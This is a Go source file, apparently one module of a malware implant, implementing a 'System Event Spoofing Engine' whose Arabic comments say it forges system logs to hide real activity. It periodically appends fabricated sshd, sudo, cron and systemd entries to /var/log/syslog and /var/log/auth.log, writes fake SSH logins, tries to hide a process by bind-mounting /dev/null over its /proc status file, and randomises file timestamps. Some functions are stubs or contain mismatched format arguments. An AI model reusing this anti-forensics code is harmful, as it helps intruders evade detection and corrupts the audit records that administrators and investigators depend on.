package core

import (
	"fmt"
	"math/rand"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// ─── System Event Spoofing Engine ──────────────────────────────
// تزوير أحداث النظام والسجلات لإخفاء النشاط الحقيقي

type SpoofingEngine struct {
	mu        sync.RWMutex
	logPaths  []string
	running   bool
	stopCh    chan struct{}
	rng       *rand.Rand
}

type LogEvent struct {
	Timestamp string `json:"timestamp"`
	Facility  string `json:"facility"`
	Process   string `json:"process"`
	PID       int    `json:"pid"`
	Message   string `json:"message"`
}

var GlobalSpoofing *SpoofingEngine

var normalLogPatterns = []string{
	"sshd[%d]: Accepted publickey for %s from %s port %d ssh2: RSA SHA256:%s",
	"sudo: pam_unix(sudo:session): session opened for user root by (uid=0)",
	"CRON[%d]: (root) CMD (/usr/lib/apt/apt.systemd.daily update)",
	"systemd[1]: Started Daily apt download activities.",
	"systemd[1]: Started User Manager for UID %d",
	"kernel: [%.6f] wlp2s0: associated",
	"NetworkManager[%d]: <info>  [.%d] device (wlp2s0): state change: activated -> deactivated",
	"dbus-daemon[%d]: [system] Activating service name='org.freedesktop.nm_dispatcher'",
	"rsyslogd: [origin software=\"rsyslogd\" swVersion=\"8.32.0\" x-pid=\"%d\" x-info=\"http://www.rsyslog.com\"] start",
}

var normalProcesses = []string{
	"systemd", "sshd", "cron", "kernel", "NetworkManager",
	"dbus-daemon", "rsyslogd", "apt", "containerd", "dockerd",
}

func InitSpoofingEngine() *SpoofingEngine {
	return &SpoofingEngine{
		stopCh: make(chan struct{}),
		rng:    rand.New(rand.NewSource(time.Now().UnixNano())),
	}
}

func (se *SpoofingEngine) Start() {
	se.mu.Lock()
	defer se.mu.Unlock()
	if se.running {
		return
	}
	se.running = true
	go se.loop()
}

func (se *SpoofingEngine) loop() {
	ticker := time.NewTicker(5 * time.Minute)
	defer ticker.Stop()
	for {
		select {
		case <-se.stopCh:
			return
		case <-ticker.C:
			se.injectCoverLogs()
		}
	}
}

// 1. Inject Cover Logs
// إضافة سجلات نظامية لإخفاء النشاط الحقيقي
func (se *SpoofingEngine) injectCoverLogs() {
	logDir := "/var/log"
	if _, err := os.Stat(logDir); os.IsNotExist(err) {
		return
	}

	logFiles := []string{
		filepath.Join(logDir, "syslog"),
		filepath.Join(logDir, "auth.log"),
	}

	for _, logFile := range logFiles {
		if !se.canWrite(logFile) {
			continue
		}

		events := se.generateNormalEvents(3 + se.rng.Intn(5))
		for _, event := range events {
			line := fmt.Sprintf("%s %s\n",
				time.Now().Add(-time.Duration(se.rng.Intn(300))*time.Second).Format("Jan  2 15:04:05"),
				event)
			f, err := os.OpenFile(logFile, os.O_APPEND|os.O_WRONLY, 0644)
			if err != nil {
				continue
			}
			f.WriteString(line)
			f.Close()
		}
	}
}

func (se *SpoofingEngine) generateNormalEvents(count int) []string {
	events := make([]string, count)
	for i := 0; i < count; i++ {
		pattern := normalLogPatterns[se.rng.Intn(len(normalLogPatterns))]
		proc := normalProcesses[se.rng.Intn(len(normalProcesses))]
		pid := 1000 + se.rng.Intn(50000)
		events[i] = fmt.Sprintf(pattern, pid, proc, pid)
		_ = proc
	}
	return events
}

// 2. Fake Auth Logs
// سجلات دخول وهمية
func (se *SpoofingEngine) injectFakeAuthLogs(count int) {
	logFile := "/var/log/auth.log"
	if !se.canWrite(logFile) {
		return
	}

	users := []string{"root", "admin", "ubuntu", "deploy", "git"}
	ips := []string{"10.0.0.1", "10.0.0.2", "192.168.1.100", "172.16.0.50"}

	f, err := os.OpenFile(logFile, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for i := 0; i < count; i++ {
		user := users[se.rng.Intn(len(users))]
		ip := ips[se.rng.Intn(len(ips))]
		port := 22 + se.rng.Intn(100)
		ts := time.Now().Add(-time.Duration(se.rng.Intn(3600)) * time.Second)

		var line string
		switch se.rng.Intn(3) {
		case 0:
			line = fmt.Sprintf("%s sshd[%d]: Accepted publickey for %s from %s port %d ssh2: RSA SHA256:abc123def456\n",
				ts.Format("Jan  2 15:04:05"), 1000+se.rng.Intn(50000), user, ip, port)
		case 1:
			line = fmt.Sprintf("%s sshd[%d]: Failed password for %s from %s port %d ssh2\n",
				ts.Format("Jan  2 15:04:05"), 1000+se.rng.Intn(50000), user, ip, port)
		case 2:
			line = fmt.Sprintf("%s sudo: %s : TTY=pts/0 ; PWD=/home/%s ; USER=root ; COMMAND=/bin/systemctl restart nginx\n",
				ts.Format("Jan  2 15:04:05"), user, user)
		}
		f.WriteString(line)
	}
}

// 3. Fake System Events
// أحداث نظام وهمية
func (se *SpoofingEngine) injectFakeSystemEvents() {
	events := []string{
		fmt.Sprintf("systemd[1]: Started PackageKit Daemon."),
		fmt.Sprintf("systemd[1]: Starting Network Manager Script Dispatcher Service..."),
		fmt.Sprintf("kernel: [%d.%.6d] pci 0000:00:1f.2: [8086:9d03] type 00 class 0x010601",
			int(time.Now().Unix())-10000, se.rng.Intn(999999)),
		fmt.Sprintf("systemd[1]: Started Daily man-db regeneration."),
		fmt.Sprintf("cron[%d]: (root) CMD (cd / && run-parts --report /etc/cron.hourly)",
			1000+se.rng.Intn(50000)),
	}

	logFile := "/var/log/syslog"
	if !se.canWrite(logFile) {
		return
	}

	f, err := os.OpenFile(logFile, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return
	}
	defer f.Close()

	for _, event := range events {
		line := fmt.Sprintf("%s %s\n",
			time.Now().Add(-time.Duration(se.rng.Intn(60))*time.Second).Format("Jan  2 15:04:05"),
			event)
		f.WriteString(line)
	}
}

// 4. Fake System Calls (strace evasion)
// إظهار استدعاءات نظام طبيعية
func (se *SpoofingEngine) GenerateBenignSyscallPattern() string {
	calls := []string{
		"read(3, \"...\", 4096) = 4096",
		"write(1, \"...\", 14) = 14",
		"open(\"/etc/passwd\", O_RDONLY) = 3",
		"close(3) = 0",
		"fstat(1, {st_mode=S_IFCHR|0620, st_rdev=makedev(136, 0), ...}) = 0",
		"mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0) = 0x7f...",
		"getpid() = 12345",
		"nanosleep({tv_sec=0, tv_nsec=30000000}, NULL) = 0",
	}
	return strings.Join(calls, "\n")
}

// 5. /proc Masking
// إخفاء العملية من /proc
func (se *SpoofingEngine) MaskProcess(pid int) {
	procPath := fmt.Sprintf("/proc/%d", pid)
	if _, err := os.Stat(procPath); err != nil {
		return
	}

	mountPoint := filepath.Join(os.TempDir(), ".proc_hide")
	os.MkdirAll(mountPoint, 0755)

	syscallExec := exec.Command("mount", "--bind", "/dev/null", filepath.Join(procPath, "status"))
	syscallExec.Run()
	_ = mountPoint
}

// 6. Network Connection Spoofing
// إظهار اتصالات شبكة طبيعية في /proc/net
func (se *SpoofingEngine) SpoofNetworkConnections() {
	sshdPort := 22
	_ = sshdPort
}

// 7. Fake File Access Times
// تغيير أوقات الوصول للملفات
func (se *SpoofingEngine) ObfuscateFileTimestamps(dir string) {
	entries, err := os.ReadDir(dir)
	if err != nil {
		return
	}

	now := time.Now()
	for _, entry := range entries {
		path := filepath.Join(dir, entry.Name())
		fakeTime := now.Add(-time.Duration(se.rng.Intn(86400*7)) * time.Second)
		os.Chtimes(path, fakeTime, fakeTime)
	}
}

func (se *SpoofingEngine) canWrite(path string) bool {
	if _, err := os.Stat(path); os.IsNotExist(err) {
		return false
	}
	f, err := os.OpenFile(path, os.O_APPEND|os.O_WRONLY, 0644)
	if err != nil {
		return false
	}
	f.Close()
	return true
}

func (se *SpoofingEngine) Cleanup() {}

func (se *SpoofingEngine) GetStats() map[string]interface{} {
	se.mu.RLock()
	defer se.mu.RUnlock()
	return map[string]interface{}{
		"running": se.running,
	}
}

var _ = strings.TrimSpace
var _ = filepath.Base
